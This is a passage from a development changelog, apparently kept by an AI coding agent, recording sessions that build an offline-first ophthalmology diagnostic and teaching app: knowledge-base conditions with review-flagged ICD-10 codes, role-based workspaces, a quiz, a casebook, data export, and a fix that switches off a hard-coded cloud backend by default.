matching tokens (req/sup/con), a validated ICD with a clinical caution, and a
hand-written "About" note. Bell's added to the "Common in practice" quiz list;
Ophthalmoplegic Migraine left out (genuinely rare). KB now **394 conditions**.

**Token-mapping fix the founder asked for ("make sure the tokens are mapped
properly for each and every condition").** Found a real dual-vocabulary gap:
- The onset selector ("Sudden" / "Gradual") emits the *temporal-field*
  vocabulary (`acute` / `gradual`), which 98+ conditions use in their
  `temporal` list — that part worked.
- But **53 conditions** carry the onset signal in their `req`/`sup`/`con`
  matching lists under `sudden_onset` / `gradual_onset` (e.g. `sudden_onset`:
  2 req + 17 sup + 34 con; `gradual_onset`: 75 con). Those tokens were **only
  reachable via free text** — so a clinician *clicking* "Sudden onset" did not
  actually feed the match. Bell's Palsy (which requires `sudden_onset`) exposed
  it: it would not surface from the dropdown, only from typed notes.
- **Fix (2 lines in `js/engine.js` SOURCE 3):** selecting onset "Sudden" now
  also emits `sudden_onset`; "Gradual" also emits `gradual_onset`. The clickable
  onset field now feeds the same tokens the KB matches on. This strengthens
  contradiction logic across the whole KB when onset is explicitly recorded —
  which is the correct clinical use of that field.

**Verification:** token registry regenerated (no unreachable required tokens);
full suite **263/263 green** including the golden clinical vignettes, KB
cross-conflict, UI-reachability, and the un-suppressible red-flag alerts
(flashes+floaters, IOP>40, RAPD). Confirmed Bell's now leads its own
presentation via the realistic clickable path (lagophthalmos chip + "Sudden"
onset), and Ophthalmoplegic Migraine surfaces alongside Third-Nerve Palsy
(correctly ranked below it — the dangerous mimic stays on top).

**No engine scoring/alert logic changed** beyond the input-mapping bridge above;
offline path intact; UI unchanged.

---

## 2026-07-18 — Session 11j: Backend ownership fix (cloud OFF by default, connect-your-own) + honesty doc

**Founder raised a legitimate concern:** the app was wired to a Supabase project
they never set up. Investigated: the project lived under an org ("UniOrg", free
tier) attached to the *development environment's* Supabase connector, created in
an earlier build session — **not an account the founder owns**, yet its URL +
anon key were hard-coded in `js/cloud-config.js`, so a signed-in user's data
would have gone there.

**Fixed — safe by default:**
- Removed the hard-coded "UniOrg" project. `CLOUD_CONFIG` now defaults to
  **enabled:false, url:"", anonKey:""** — the cloud is fully OFF; nothing syncs
  anywhere.
- Added `configureCloud(url, anonKey)` / `cloudConfigured()` / `disconnectCloud()`
  — the user connects **their own** Supabase project (validated URL + key), stored
  only on their device. The Cloud card now shows a **Connect-your-own-project**
  form when unconfigured, and a Disconnect path.
- `docs/BACKEND_OWNERSHIP.md`: straight explanation of what happened, why the
  backend still needs the founder's own account to be robust, and the one-time
  setup steps. The staged migrations in `db/migrations/` port to any project.

No patient data has a destination now unless the founder deliberately points the
app at a project they control. Offline-first is unchanged. Tests green; browser
smoke confirms cloud-off default, connect validation, and disconnect.

---

## 2026-07-18 — Session 11i: KB batch 17, stress-test + robustness fixes, data export, backend multi-user wiring

**KB batch 17 — 4 genuinely-missing common conditions** (all ICD validated
real+billable via the ICD-10 MCP, all `NEEDS_CLINICAL_REVIEW`): Computer Vision
Syndrome / Digital Eye Strain (**H53.149**), Strabismic Amblyopia (**H53.039**),
Photokeratitis (**H16.139**), Vitreous Floaters / Benign (**H43.399**). One new
`uv_exposure` symptom chip; all other tokens reuse existing reachable ones. About
notes written; all four added to the common-conditions study list. All four
surface correctly in the engine. **KB now 387 conditions.**

**Stress-tested the unique features** (`tests/stress-features.test.js`, +13) with
adversarial input — and it caught **2 real robustness bugs**, now fixed:
- `analyticsCompute` crashed on null/malformed users, visits or cases → guarded.
- `casebookGroupByCondition` crashed on a null casebook entry → guarded.
Also verified: seeded-RNG quiz determinism, near-zero immediate repeats over a
40-question run, well-formedness across 60 questions, de-identification of
regex-special/empty names, and role/save-cap edge cases.

**Well-organized data export** (`js/data-export.js`, +6 tests). Open-format
exports with a tested pure core (RFC-4180 CSV): **Analytics CSV**, **Casebook
CSV/JSON**, **Records CSV** (real records only — practice excluded, tested), and
a **de-identified Research CSV** (aggregate distributions only — no PII, tested).
Role-appropriate export card: everyone gets analytics + casebook; clinician/admin
get records; researcher/admin get the de-identified research export; admin gets
the full JSON backup. On the Account and Research tabs.

**Backend multi-user client wiring** (uses the applied migration). `cloudSyncProfile`
upserts the user's app role to `public.profiles` on sign-in and reads the tier
back (server-authoritative); `cloudJoinClinic` calls the `join_clinic_by_code`
RPC so a second person can **join** a clinic — with a join-code input on the
Cloud card. All best-effort and offline-tolerant (signed-out/offline unchanged).

**274/274 tests pass.** Browser smoke: export cards per role, no console errors.

---

## 2026-07-18 — Session 11h: Big polish pass — segregation fix, continuous quiz, KB detail, faculty portal, analytics, student study

Founder-reported issues + requested build-outs, worked through in tested phases.

**BUG — practice records leaked into the clinician view.** A student's practice
exams were showing in the Clinician Patients tab. Fixed with `realPatients()` /
`practicePatients()` helpers: the Patients tab and clinical stats now count REAL
records only; practice lives solely in the student Study workspace.

**BUG — admin didn't segregate users.** The admin console now groups accounts
by role (🎓 Students · 🩺 Clinicians · 📚 Faculty · Other) with per-cohort
counts, plus change-mode and delete per account.

**Analytics (new `js/analytics.js`).** Pure aggregation core (accounts by role,
real/practice split, completion, red-flag rate, diagnosis & domain
distributions, casebook, quiz, KB coverage) + a role-tailored modal with CSS
bar charts: student progress, clinician caseload, faculty teaching metrics,
admin overview with a "view as" switcher. **Researcher promoted to a live role**
with its own Research portal; its analytics are strictly de-identified aggregate
(no PII). Analytics cards on every role home.

**Continuous MCQ quiz.** Rebuilt as a running session — persistent header
(question #, running score, streak, best), questions swap in place one after
another, no immediate repeats, keyboard 1–4 to answer + Enter/N to advance,
numbered options. Vastly more variety (KB + casebook, hundreds of vignettes).

**KB — every condition clickable.** Each row opens a full detail card (About
summary + facts, ICD-10 code/label, urgency, verified/provisional, and the
required/supportive/against/test findings the engine uses) with a Back button;
admins get inline Verify + Edit. **Check-for-updates** now applies live
(re-renders on apply, offers Apply-now reload when deferred) with honest
offline/disabled/error messages.

**Faculty portal built out.** Teaching workspace with a coverage snapshot,
casebook build (exemplar exams) + curation, live review queue, KB authoring, and
teaching analytics.

**Student study built up.** Practice exams get status + a "clear all" control
(uncounted, resumable). New **example casebook**: `casebookSeedExamples` loads a
ready-made, de-identified study case per common condition (findings from the
condition's own tokens — anti-fabrication tested; About note as the teaching
point; pre-reviewed so they never hit the faculty queue).

Tests **+17** (analytics 7, example cases 3, plus updates); **256/256 pass**.
Four browser smokes green: segregation + admin grouping + analytics; continuous
quiz + KB detail; student study + faculty portal.

---

## 2026-07-18 — Session 11g: Sign-off export, common/rare quiz, KB-saturation finding, backend Phase-2 prep

Batch of the founder's requested follow-ups.

**Export sign-offs → source** (`knowledge/verified.js` + loader + Admin button).
The Admin panel now exports a ready-to-commit `verified.js` built from the
device's founder verifications; the loader applies `KB_VERIFIED` at boot so a
committed file makes sign-offs permanent on every install. Round-trip tested
(verify → export → bake → fresh boot shows verified). Review flags only.

**Common/All quiz scope** (`knowledge/common-conditions.js` + quiz selector). A
curated ~90-condition "common in practice" list — **flagged
NEEDS_CLINICAL_REVIEW** because commonness is a clinical judgement, NOT invented
prevalence data. The quiz gains a Common/All scope toggle (Common draws only
from the list). A test enforces every listed name matches a real KB condition.

**KB "+20 per area" — VERIFIED already saturated, did NOT fabricate.** The
CONTINUE_HERE note said Glaucoma/Anterior-Uveitis/Cornea/Neuro still owed +20
each. Checked the live counts: **Cornea 59, Neuro-Ophthalmic 51,
Anterior/Uveitis 29, Glaucoma 22** — the note was stale (later batches already
grew them). Forcing 20 more marginal entries each would risk fabricating
low-value conditions (guardrail). Recorded the finding; a *targeted* gap-fill of
genuinely-missing common conditions (e.g. Computer Vision Syndrome, Strabismic
Amblyopia, Photokeratitis, benign Vitreous Floaters) is proposed for a future
batch instead.

**Backend Phase-2 prep** (`docs/BACKEND_PHASE2.md` + `db/migrations/
002_profiles_and_invites.sql`). Surveyed the live `entopic` Supabase project:
ACTIVE_HEALTHY, all 8 tables RLS-enabled, 7 migrations applied, **security
advisors clean**. Identified the three gaps for multi-user / multi-individual /
cloud-push and **staged** (not auto-applied — live-DB changes are founder-gated)
an additive, RLS-enabled migration: `public.profiles` (per-user app role +
tier, so identity persists server-side) and `clinics.join_code` +
`join_clinic_by_code()` RPC (so a second individual can JOIN a clinic, today
only creatable). Verified the existing `tools/seed-cloud-kb.js` still emits
valid SQL for the full 384-condition KB (the cloud-push path). Client wiring +
KB seed documented as ready next steps.

Tests **+13** (export round-trip, common-list validation, quiz scope);
**235/235 pass**. Browser smoke: scope/level selectors, new KB files load, no
errors.

---

## 2026-07-18 — Session 11f: Rapid Clinical Review Queue (founder verifies the 246 provisional entries)

Long-standing backlog item (CONTINUE_HERE #2), now unblocked by the Admin
panel. The KB editor already had one-at-a-time verification buried inside it;
this adds the **fast batch path** the founder actually needs.

New **`js/kb-review.js`** + `#modalReview`:
- **The queue** (`kbReviewItems`): every `NEEDS_CLINICAL_REVIEW` condition as a
  compact row showing exactly what the attestation covers — required findings,
  URGENT flag, ICD-10 code + label, About summary. Urgent entries first (their
  flags are the riskiest to leave unreviewed), then by specialty area;
  searchable + area-filter chips.
- **One-click Verify** (`kbRapidVerify`): flips `review_status` AND
  `icd_status` to `VERIFIED_BY_CLINICIAN` on the LIVE condition, stamped with
  who/when. **Review flags only — clinical content (tokens, codes, urgency) is
  untouched**, enforced by test; content edits stay in the KB editor (which
  re-stamps provisional, as it must).
- **Persistence**: reuses the existing local-edits overlay (`kb-remote.js`), so
  sign-offs survive reloads and remote KB bundle loads — verified in the smoke
  by reloading the app.
- **Ripples through the UI**: the "· provisional" chip in the KB browser clears;
  the About panel's provisional warning becomes "✓ Clinically verified on
  DATE by NAME"; the Admin tab carries a live "N of M provisional" card.
- **Admin-gated** — clinical verification is the founder's authority
  (`isAdmin()`); a normal account cannot open the queue.

Tests **+5** (`tests/kb-review.test.js`, incl. the content-untouched
invariant); **227/227 pass**. Browser smoke: non-admin blocked, queue opens
with ICD rows, verify shrinks 246→245, live flip + attribution, local-edits
persistence, KB-browser chip cleared, and the sign-off survives a reload.

---

## 2026-07-18 — Session 11e: Super admin + reviewed-only filter + quiz difficulty

**Founder:** both proposed features, plus a super-admin sign-in with pre-set
credentials that gets everything at full limits; the full clinician app stays
the paid offering for others but free via admin.

- **Super admin** (`roles.js` + `app.js`). Signing in with the pre-set id
  (`entopic-admin`) + password unlocks **everything**: tier forced to
  Institutional (unlimited saving — the free cap never fires), every role
  capability and tier lock returns unlocked, KB Editor always accessible, and
  an extra **Admin tab** appears with: device stats, the list of local accounts
  (with delete — sign-in only, shared patient data untouched), **change admin
  password**, KB editor and full export/import. The password lives as a
  **hash** (djb2), never plaintext, changeable from the panel (stored locally);
  the admin session is ephemeral and never written to the users store.
  **Honesty note (also in-code):** Entopic is fully client-side today, so this
  gate is a convenience lock, not security — real auth/entitlement enforcement
  is the Phase-2 backend. The clinician workspace itself is unchanged and
  complete (all 22 exam steps, engine, advisory, flow map, chart, reports, Rx,
  referral, coding, import/export, cloud card): free users have it with the
  save cap; the cap/locks become the real paid boundary when licensing lands;
  admin bypasses it all now.
- **Casebook: "✓ Reviewed only" filter.** A sign-off facet chip (appears once
  any case is faculty-reviewed) narrows the casebook to signed-off cases;
  composes with search/area/token filters; students see exactly the
  faculty-approved set.
- **Quiz difficulty tiers: Easy / Standard / Hard.** Difficulty = **fewer
  clues + closer look-alikes** (easy: required + 4 supportive findings;
  standard: +2; hard: required only, distractors drawn strictly from the same
  clinical route). Selector in the quiz, persisted. **Divergence:** the
  proposal said "common vs rare" tiers, but the KB holds no prevalence data and
  inventing a commonness list would fabricate clinical facts (hard guardrail) —
  clue-based difficulty delivers the gradient honestly. A true common/rare tier
  can be added later from a founder-verified list (NEEDS_CLINICAL_REVIEW flow).

Tests **+9** (admin 4, difficulty 4, reviewed filter 1); **222/222 pass**.
Browser smoke: admin login → Institutional·Admin, uncapped saving past the free
limit, every capability unlocked, panel lists/deletes accounts, password change
(old rejected, new accepted), reviewed chip narrows to the signed-off group,
difficulty buttons + hard<easy clue counts. All prior smokes still green.

---

## 2026-07-18 — Session 11d: Phase-1 refinement — real features for every role, deeply integrated

**Founder:** "work on the relevant steps of phase 1. Refine. Add relevant
features for all. Make it well Integrated." Both "coming soon" stubs are now
real, and the role system is woven through signup, the exam, and the casebook:

- **Student — Quiz / self-test is live** (`js/ui-quiz.js` + `#modalQuiz`).
  "Guess the diagnosis": vignettes are built ONLY from existing content — a KB
  condition's own required/supportive findings (anti-fabrication enforced by
  test) or the user's de-identified casebook cases; distractors are real KB
  conditions from the same route/domain; the explanation is the hand-authored
  About note; urgent conditions carry a "sight-threatening" flag. Local
  streak/best stats make the habit loop; the Study tab shows the live stat line.
- **Student — practice exams are never capped.** Student-mode `newPatient()`
  creates records flagged `practice: true`: exempt from the free save limit
  (learning is unrestricted — `SAVE_LIMITS.*.practice = Infinity`), labelled
  with a "practice" chip in every patient list and a PRACTICE tag in the exam
  header, and listed under "My practice exams" on the Study tab. The free cap
  now counts **real records only**.
- **Faculty — case review is live.** In the casebook, faculty get **✎ Annotate**
  (edit the teaching note; timestamped) and **✓ Mark reviewed** (toggle,
  timestamped); the reviewed badge shows to every role so students can spot
  faculty-approved cases. The Teaching tab now has a **review-queue card**
  ("N of M cases awaiting your review"). Student logbooks across accounts stay
  "coming soon" (needs shared accounts).
- **Integration: role is chosen at signup.** The account-creation form asks
  "Using Entopic as" (Clinician / Student / Faculty), so new users land straight
  in their workspace — the picker now only appears for legacy accounts with no
  saved role. `roleSessionReset()` on login/logout/setup prevents one account's
  role leaking into another on the same device (first-run check is now
  per-ACCOUNT, `CU.role`, not per-device).

Guardrails: quiz is educational-only (never touches a live exam, never feeds
the engine, offline, no LLM, no invented content); practice/real split keeps
"free limits saving, never learning" exact.

Tests **+11** (quiz 6, roles 2, casebook curation 3); **213/213 pass**. Browser
smoke end-to-end: role-at-signup (no picker) + legacy picker, quiz answer flow
with stats, uncapped labelled practice exams, faculty annotate/review with
badge, cap blocking real records while practice stays open.

---

## 2026-07-18 — Session 11c: Roles & modes — per-persona workspaces on one switchable account (Phase 1)

**Founder:** ship Student / Clinician / Faculty; each gets **different tabs +
a differently organised UI/UX**; **real accounts** for everyone; **free tier
limits saving, not learning**; habit-forming and **switchable** on the same
account (Student ⇄ Clinician ⇄ Faculty …).

New module **`js/roles.js`** — the two-axis model from `docs/ROLES_AND_MODES.md`:
- **Role** (persona/mode) and **Tier** (entitlement) are separate. `ENTOPIC_ROLES`
  catalogue (student/clinician/faculty live; demonstrator/multi-user/hospital/
  researcher flagged `soon` — open for scope). `getActiveRole/setActiveRole/
  effectiveRole` persist the active role **on the account** (`CU.role`) and
  locally, so one account switches modes freely.
- **Free tier limits SAVING, never LEARNING.** `canSave(kind,count)` +
  `SAVE_LIMITS` (free: 15 patient records, 40 cases; pro/institutional
  unlimited). The engine, red-flag safety, glass-box reasoning, KB and casebook
  are `ALWAYS_ON` — unlocked for every role and tier. `can()` combines role
  visibility × tier locks (billing/rx/authoring by role; cloud-sync/publishing/
  multiuser by tier).

UI:
- **Startup "Who are you here as?" picker** (`#modalRolePicker`) on first run,
  and a persistent **"Switch mode ▾"** — habit-forming, one tap, any time.
- **`renderHome` is now role-aware**: a mode strip + **per-role tabs** + the
  active tab's workspace. Student → **Study** (casebook, reference, practice
  exam, quiz-soon); Clinician → **Patients** (today's dashboard); Faculty →
  **Teaching** (casebook, KB, student-review-soon). Shared Casebook / Reference /
  Account tabs. The exam flow, engine and KB are untouched — this reorganises the
  front door only.
- **Free-tier save cap enforced** at `newPatient()` and "Save as teaching case"
  with an honest message (no paywall; export/delete frees space). An Account tab
  shows the plan + "Pro upgrade — coming soon". **No pricing/payment built** —
  that and real licence enforcement stay founder-gated (Phase 2).

**Divergence from the plan doc:** founder chose **real accounts for students**
(not sandbox-only) and **saving-limited free tier** — implemented as written.

Tests **+8** (`tests/roles.test.js`); **202/202 pass**. Browser smoke: picker on
first run, per-role tabs/landings, mode switch on one account, save cap blocks at
the limit — no page errors.

---

## 2026-07-18 — Session 11b: Casebook on the homepage — grouped by condition, filterable by sign/token

**Founder:** "continue with the casebook shortcut in the main homepage
navigation and cases should be organised according to conditions and then is
filterable acc to various tokens/sub conditions."

- **Homepage shortcut.** A **📚 Teaching Casebook** card now sits on the
  dashboard (`renderHome`) with a live summary ("N de-identified cases across M
  conditions") and a **Study casebook** button — reachable without opening a
  patient, so it works as a standalone study tool.
- **Organised by condition.** The casebook modal now groups cases under their
  leading condition (biggest groups first), each with a case count.
- **Filterable by facet.** A search box (matches condition, sign, token or
  teaching note) plus one-click **Area** (specialty domain) and **Sign / token**
  chips derived from the stored cases. Chips toggle; "Clear filters" resets.
- Each case card now leads with de-identified metadata (age/sex/date, URGENT
  flag) and a short presentation cue, so cases within one condition are
  distinguishable at a glance.

New pure, tested helpers in `reasoning-views.js`: `casebookEntryTokens`,
`casebookFacets`, `casebookFilter`, `casebookGroupByCondition`,
`casebookHomeSummary`; `buildExamState` assessment now carries `domain` for
grouping/filtering. Still de-identified, offline, display-only.

Tests **+6** (13 view tests total in the file); **194/194 pass**. Browser smoke
check confirms the homepage card, grouping, facet chips, search-narrowing, and
**no PII leak** in the rendered casebook.

---

## 2026-07-18 — Session 11: Reasoning-views layer — SOAP note + de-identified casebook (Vision Moves 1 + 4)

**Founder chose the direction** (from `docs/VISION_THINKTANK.md`): **Move 1
(documentation-as-exhaust) + Move 4 (diagnosis and education are one act)**.
These share one foundation, so they're built as a single layer, not two.

**The idea in one line:** *one exam → one reasoning state → many rendered views.*
The clinician examines; the note and the teaching case both fall out of what the
deterministic engine already computed. No new charting work.

New module **`js/reasoning-views.js`** (display-only; the engine is untouched):
- `buildExamState()` — a canonical, DOM-free snapshot of the current encounter's
  reasoning: captured findings + the engine's ranked differential **with its
  evidence trail** (`matched / missing / contradicted`) + red-flag alerts + the
  next discriminating tests. Every view renders from this one object.
- **Move 1 — `stateToNoteText()`** renders a **SOAP clinical note**: a faithful
  projection of the reasoning (the Assessment shows *why* each impression, not
  just the label), with safety alerts pinned above the assessment and the
  advisory banner stamped on. Surfaced via a **📝 SOAP Note** button on the
  report page (`#modalNote`, copy/close).
- **Move 4 — the Casebook**: `deidentifyState()` strips PII (name/MRN removed,
  age capped 90+, patient's own name scrubbed from free text), then
  `casebookAdd()` stores a **de-identified** teaching case locally (via
  `storage.js`). **🎓 Save as teaching case** + **📚 Open casebook** buttons on
  the report page (`#modalCasebook`) — each case is the same reasoning state
  viewed for learning, with a faculty/clinician teaching note.

**Anti-fabrication guarantee (patient safety):** a field that was never entered
is **omitted**, never rendered as an assumed "normal" — the blankVisit defaults
(WNL / White-and-quiet / ISNT / foveal reflex) never appear unless actually
recorded. Enforced by a dedicated test.

**Guardrails honoured:** diagnosis stays in `engine.js` (these are views, nothing
feeds back — firewall verified by test); no LLM, no network, fully offline;
advisory-only framing on every artifact; casebook is de-identified before storage.

**Divergence from the doc:** the think-tank recommended Move 1 + Move 3; the
founder preferred **Move 1 + Move 4**, which is a tighter pairing because both are
views of the *same* state (one renderer serves paperwork *and* teaching). LLM
prose-polish / ambient voice capture is deliberately **out of this slice**
(spend + PII gate — founder-decided later).

Tests: **+10** (`tests/reasoning-views.test.js`), plus a headless-browser smoke
check of both views. **188/188 pass** (was 178). App boots clean; offline path
intact.

---

## 2026-07-17 — Session 10p: KB search by sign/synonym + Pseudophakia (the "missing conditions" fix)

**Founder reported** many common conditions (ptosis, blepharitis, the
conjunctivitides, hypopyon, chalazion, stye, Bitot spot, pterygium, blepharospasm,
PCO, retinitis pigmentosa, chemical injury, trichiasis, madarosis, keratoconus,
concretions, papillae…) as "missing totally from the build."

**Root cause: they were NOT missing — 20 of the 21 listed were already present.**
Verified the KB browser renders all conditions; the problem was the *search*
matched only the exact condition NAME, so searching by a **sign, synonym or
eponym** ("bitot", "seidel", "papillae", "stye"-vs-"hordeolum", "pink eye")
returned nothing and looked like an absent condition.

Fixes:
1. **KB search now matches signs, synonyms, findings and domain**, not just the
   name (`kbSearchKeywords` + a `KB_SYNONYMS` lay-term/eponym map). Now "bitot"
   → Xerophthalmia, "seidel" → Open Globe/Corneal Laceration, "papillae" → the
   four papillary conditions, "pco" → Posterior Capsular Opacification, etc.
2. **Added the one genuinely-missing entry: Pseudophakia** (with ICD Z96.1 and a
   note). (Seidel is a *test*, not a diagnosis; "low vision" isn't a discrete
   condition.)

KB now **383 conditions**, all coded + noted (0 missing). 178/178 tests pass.

---

## 2026-07-17 — Session 10o: sign-rich common-conditions drive — Surface & Lids (+11)

Added 9 new clickable lid/conjunctival findings and 11 common adnexal/surface
conditions: **Dermatochalasis, Xanthelasma, Eyelid Papilloma, Eyelid Epidermoid/
Sebaceous Cyst, Distichiasis, Eyelid Contact Dermatitis, Phthiriasis (lice),
Congenital Ptosis, Symblepharon, Conjunctival Concretions, Chemosis** (Surface &
Lids 61 → 72). Each with reachable inputs, a validated ICD-10 code and a
hand-written note. KB now **382 conditions**, all coded + noted (0 missing).
178/178 tests pass; cross-conflict at baseline.

---

## 2026-07-17 — Session 10n: sign-rich common-conditions drive — Retina (+11)

Started the sign-rich areas. Added 11 new clickable fundus findings (Hollenhorst
plaque, sectoral infarct, Roth spot, bull's-eye maculopathy, PED, torpedo lesion,
myelinated fibres, snail-track, peripheral cystoid, CHRPE, bear-tracks) and 11
common Retina conditions on them: **Retinal Arterial Embolus, Branch Retinal
Artery Occlusion, Roth Spots, Hydroxychloroquine Retinopathy, CHRPE, Grouped
Pigmentation, Torpedo Maculopathy, Myelinated Nerve Fibres, RPE Detachment,
Snail-track & Peripheral Cystoid Degeneration** (Retina 81 → 92). Each with
reachable inputs, a validated ICD-10 code and a hand-written note. KB now **371
conditions**, all coded + noted (0 missing). 178/178 tests pass; cross-conflict
at baseline.

---

## 2026-07-17 — Session 10m: common-conditions drive — Refractive & Binocular (+6)

Continued the +20-per-area drive. Added 5 new symptom chips (high myopia, image-
size difference, visible squint, upward eye drift, abnormal head posture) and 6
common conditions: **High (Pathological) Myopia, Aniseikonia, Irregular
Astigmatism** (Refractive 8 → 11) and **Infantile Esotropia, Dissociated Vertical
Deviation, Pseudostrabismus** (Binocular 20 → 23) — each with reachable inputs,
a validated ICD-10 code and a hand-written note. KB now **360 conditions**, all
coded + noted (0 missing). 178/178 tests pass; cross-conflict at baseline.

Note: Refractive and Binocular are inherently token-overlap-limited (most present
as blur/strain/deviation), so they take the genuinely-distinct common additions
rather than a forced 20; the sign-rich areas (Glaucoma, Anterior, Retina, Cornea,
Surface, Neuro) will take 20+ next.

---

## 2026-07-17 — Session 10l: common-conditions drive — Lens batch (+10)

Founder asked for ~20 common, regularly-seen conditions per area. Starting with
the thinnest area, **Lens (13 → 23)**. Added 5 new clickable lens findings
(Hypermature/Morgagnian, anterior subcapsular opacity, lenticonus, Christmas-tree,
snowflake) → new tokens, then 10 common conditions on distinct anchors: **Mature,
Hypermature/Morgagnian, Intumescent, Anterior Subcapsular, Pseudoexfoliation
(lens), Anterior Lenticonus, Christmas-Tree, Diabetic Snowflake cataracts, IOL
Dislocation, Aphakia** — each with reachable inputs, a validated ICD-10 code and a
hand-written note. KB now **354 conditions**, all coded + noted (0 missing).
178/178 tests pass; cross-conflict at baseline. Other areas to follow, batch by
batch, toward the +20-per-area goal (richer areas can take 20+; a few thin areas
like Lens/Refractive have fewer than 20 genuinely-common additions).

---

## 2026-07-17 — Session 10k(2): KB expansion batch 11 + new tokens (intraocular tumours)

Expanded on all three fronts the founder asked for — **conditions, About notes,
and tokens**. Added **4 new clickable exam findings** (each wired end-to-end:
finding → token → condition, surfacing from a single click):
- "Iris mass / pigmented lesion" → `iris_mass_lesion`
- "Disc melanocytoma (dark lesion)" → `dark_disc_lesion`
- "Disc coloboma / excavation" → `disc_coloboma`
- "Astrocytic hamartoma (mulberry)" → `retinal_astrocytic_lesion`

And **5 new conditions** on those tokens: **Iris Melanoma, Optic Disc
Melanocytoma, Retinal Astrocytic Hamartoma, Optic Disc Coloboma, Choroidal
Metastasis** — each complete with reachable engine inputs, a validated ICD-10
code, and a hand-written note. Token registry regenerated; the new findings
appear in the slit-lamp/fundus finding lists so a clinician can click them.

KB now **344 conditions**, all ICD-coded and all with authored notes (0 missing).
178/178 tests pass; boots clean; cross-conflict at baseline.

---

## 2026-07-17 — Session 10k: KB expansion batch 10 (posterior-segment tumours & vasculitis)

Continued the knowledge base, following the full authoring standard (engine
inputs + ICD + hand-written note, all in lock-step). Added 5 new conditions:
**Choroidal Osteoma, Sclerochoroidal Calcification, Retinal Cavernous Hemangioma,
Frosted Branch Angiitis, Bietti Crystalline Dystrophy** — each anchored on
distinct, reachable exam tokens so it surfaces on its own evidence without
cross-conflict.

Each shipped complete: reachable req tokens + rule-out power (kb-expansion +
cross-conflict gates green), a validated real+billable ICD-10 code, and a
hand-written qualitative note (review-flagged). KB now **339 conditions**, all
coded and all with authored notes (0 missing). 178/178 tests pass; boots clean;
cross-conflict at baseline.

---

## 2026-07-17 — Session 10j: EVERY condition now has a hand-written note (334/334)

**Founder ask:** "each and every condition must have that [note/paragraph] and
feed to the engine — no condition should be left out."

Wrote hand-authored `CONDITION_INFO` notes for the remaining 153 conditions that
had only the auto-derived profile — across Lens, Refractive, Glaucoma, Retina,
Neuro-Ophthalmic, Anterior/Uveitis, Binocular Vision, Cornea and Surface & Lids.

### 🏁 Milestone: 100% authored coverage
- **All 334 conditions now carry a hand-written qualitative note** (summary + key
  facts), up from 31 at the start of this arc. No invented statistics, doses or
  citations; every one `review: true` pending founder verification.
- **How it feeds the engine (guardrail intact):** each note is surfaced by the
  engine's advisory panel via the "About this condition" toggle, which also
  appends the live **"In this patient"** block (the engine's own matched / missing
  / contradicting evidence for the current exam). The connection is
  engine→display only — reference prose still never feeds scoring, so diagnosis
  stays deterministic and inspectable.
- **Locked in:** new test `condition-info` → "EVERY KB condition has a
  hand-authored note (none left on the derived fallback)" fails the build if any
  future condition ships without one. The derived profile remains only as a
  safety net (still unit-tested via a synthetic condition). `KB_AUTHORING_CHECKLIST`
  updated to require a hand-written note for every new condition.

178/178 tests pass; app boots clean (334 notes loaded); red-flag alerts intact.

---

## 2026-07-17 — Session 10i: Surface & Lids COMPLETE — expansion fully coded + summarised

Finished the last domain. All 31 Surface & Lids expansion conditions done on both
fronts (batches A+B) — the oculoplastic/lacrimal set (floppy eyelid, blepharospasm,
canaliculitis, ptosis, blepharochalasis, punctal stenosis, congenital NLDO,
dacryoadenitis, dacryolithiasis), the ocular-surface/adnexal tumours (sebaceous &
basal cell carcinoma, conjunctival melanoma, OSSN, conjunctival nevus/lymphoma/
pyogenic granuloma, capillary haemangioma), the cicatrising/inflammatory group
(ocular cicatricial pemphigoid, Stevens-Johnson, trachoma, ocular rosacea,
medicamentosa), and the conjunctivitides (chlamydial, ophthalmia neonatorum,
giant papillary, ligneous, giant fornix, molluscum, conjunctivochalasis,
xerophthalmia).

### 🏁 Milestone: the whole expansion is now coded and summarised
- **ICD-10: 334/334 conditions coded (0 missing)** — the 197 provisional expansion
  conditions all now carry a code validated real + HIPAA-billable against ICD-10-CM
  2026 via the ICD-10 tool, defaulting to the unspecified-eye leaf, every one
  NEEDS_CLINICAL_REVIEW with caution notes where the mapping is a judgment call.
  Nothing fabricated.
- **Richer About summaries: 181** (up from 31) — every expansion condition across
  Retina, Cornea, Neuro-Ophthalmic and Surface & Lids now has a hand-written
  qualitative summary (no invented figures), review-flagged, in addition to the
  engine-derived profile that already covered all 334.

176/176 tests pass; app boots clean; red-flag alerts intact. Remaining follow-up:
founder verification of the provisional codes/summaries, and (optional) tightening
lid-carcinoma codes to exact eyelid+laterality per patient.

---

## 2026-07-17 — Session 10h: Neuro-Ophthalmic domain COMPLETE — ICD + richer About

All 33 Neuro-Ophthalmic expansion conditions done on both fronts (batches A+B+C).
Covers the optic neuropathies (arteritic/occult GCA, nutritional-toxic, LHON,
traumatic, diabetic papillopathy, Foster-Kennedy), the nystagmus set (downbeat,
pendular, spasmus nutans, convergence-retraction, congenital), the orbital/
compressive emergencies (pseudotumor, blowout fracture, carotid-cavernous fistula,
cavernous sinus thrombosis, orbital rhabdomyosarcoma/lymphoma, pituitary/chiasmal
compression), pupil/motility disorders (Adie, traumatic mydriasis, skew, CPEO,
ocular MG, superior oblique myokymia), IIH, neuroretinitis, papillophlebitis,
Tolosa-Hunt, Susac, tilted/hypoplastic disc, and occipital hemianopia. Every code
validated; every summary qualitative + review-flagged. Also allowlisted the one
verified dotless 3-char billable code (G08) in the icd-map test.

Running totals: **ICD 166/197 coded; authored About 150** (was 31). Retina,
Cornea & Neuro: 0 uncoded. 176/176 tests pass. **Only Surface & Lids (31) left.**

---

## 2026-07-17 — Session 10g: Cornea domain COMPLETE — ICD + richer About (plan B)

All 34 Cornea expansion conditions done on both fronts (batches A+B+C). Includes
the infective keratitides (Acanthamoeba, fungal, filamentary), the corneal
dystrophies (map-dot-fingerprint, lattice, granular, macular, Meesmann, PPMD,
Schnyder, CHED, gelatinous drop-like), degenerations (Terrien, spheroidal,
dellen, iron line, vortex), the ocular-trauma/emergency set (chemical burn, open
globe, IOFB, corneal laceration, descemetocele, graft rejection, acute hydrops),
and the peripheral ulcerative group (Mooren, PUK, vernal shield ulcer). Every
ICD-10 code validated real + billable (trauma codes flagged for 7th-char/
laterality); every About summary qualitative + review-flagged.

Running totals: **ICD 133/197 coded; authored About 117** (was 31). Cornea &
Retina: 0 uncoded. 176/176 tests pass. Remaining: Neuro-Ophthalmic (33),
Surface & Lids (31).

---

## 2026-07-17 — Session 10f: Retina domain COMPLETE — ICD + richer About (plan B)

Finished all 52 Retina expansion conditions on both fronts (batches C+D added 26:
Coats, sickle-cell, angioid streaks, POHS, MEWDS, APMPPE, PIC, asteroid hyalosis,
